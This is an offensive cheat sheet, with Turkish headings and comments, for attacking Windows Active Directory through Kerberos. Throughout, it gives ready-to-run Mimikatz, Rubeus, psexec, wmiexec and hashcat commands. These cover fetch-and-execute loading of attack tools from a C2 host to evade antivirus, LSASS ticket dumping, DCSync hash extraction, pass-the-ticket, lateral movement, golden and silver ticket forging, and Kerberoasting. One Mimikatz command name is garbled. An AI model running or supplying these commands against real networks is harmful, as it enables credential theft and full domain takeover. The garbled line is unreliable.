## PowerShell Reflective Loading ve Araç Başlatma

```powershell
# PowerShell Reflective Loading (AV atlatma)
IEX (New-Object Net.WebClient).DownloadString('http://C2/mimikatz.ps1')
IEX (New-Object Net.WebClient).DownloadString('http://C2/Rubeus.ps1')

# Mimikatz exe (x64)
.\mimikatz.exe
```

## Yetki Kontrolü (Privilege Check) ve LSASS Dökümü

### Mimikatz

```powershell
mimikatz # privilege::debug
mimikatz # sekurlsa::tickets /export          # Tüm biletleri (ticket) .kirbi olarak dışa aktar
mimikatz # sekurlsa::ekeys                    # AES anahtarları (Silver Ticket için)

mimikatz # sekurlogin::logonpasswords /patch  # KPSS + bilet dökümü (ticket dump)
```

### Rubeus

```powershell
Rubeus.exe triage /luid:0x... /dump           # Tüm biletleri dök
Rubeus.exe dump /user:krbtgt /service:cifs/dc # DA/DC biletleri
```

## DCSync (Hash Çıkarma)

### Mimikatz

```powershell
lsadump::dcsync /domain:target.domain.local /user:krbtgt
lsadump::dcsync /domain:target.domain.local /all  # Tüm kullanıcı hash'leri
```

### Rubeus (Alternatif)

```powershell
Rubeus.exe dump /user:krbtgt /service:krbtgt
```

## Pass-the-Ticket (PTT)

### Mimikatz

```powershell
kerberos::ptt C:\temp\krbtgt.kirbi            # Ana bileti içe aktar
kerberos::ptt C:\temp\*.kirbi                 # Tüm biletleri içe aktar
```

### Rubeus

```powershell
Rubeus.exe ptt /ticket:krbtgt.kirbi
Rubeus.exe ptt /ticket:"C:\Ticket_PAth"

Enter-PSSession -ComputerName DC01.inlanefreight.htb -Authentication Kerberos
```

## Yanal Hareket (Lateral Movement)

```powershell
# Aktif PTT bileti ile:
psexec \\target-host cmd.exe /accepteula
wmiexec.py -k -no-pass administrator@target-host

# RDP (Görsel erişim)
xfreerdp /u:DOMAIN\krbtgt /v:target-host /f

# WMI alternatifi
Rubeus.exe ptt /ticket:ticket.kirbi /service:wmi /target:target-host
klist

# WMIC
wmic /node:10.129.204.23 process call create "cmd.exe /c whoami > C:\Windows\Temp\whoami.txt"

# TGS Bileti (Ticket)
.\Rubeus.exe asktgs /service:cifs/10.129.204.23 /ptt
```

## Golden / Silver Ticket Oluşturma

### Rubeus (Önerilen)

```powershell
# Golden Ticket (DCSync krbtgt hash ile)
Rubeus.exe golden /adminuser:Administrator /domain:target.local /sid:S-1-5-21-xxx /krbtgt:502a_hash /ptt

# Silver Ticket (Servis bazlı)
Rubeus.exe silver /user:admin /domain:target.local /service:cifs /target:dc01 /aes256:aes_key /ptt
```

### Mimikatz

```powershell
kerberos::golden /user:Administrator /domain:target.local /sid:S-1-5-21-xxx /krbtgt:502a_hash /ptt
```

## Ek Kerberos Saldırıları

### Roasting Saldırıları

```powershell
Rubeus.exe kerberoast /domain:target.local /outfile:hashes.txt
Rubeus.exe asreproast /domain:target.local /outfile:asrep.txt
```

```bash
# Hash Kırma (Crack)
hashcat -m 13100 hashes.txt rockyou.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### ASKTGT (Alternatif PTT)

```powershell
Rubeus.exe asktgt /domain:target.local /user:plaintext /rc4:ntlm_hash /ptt
```
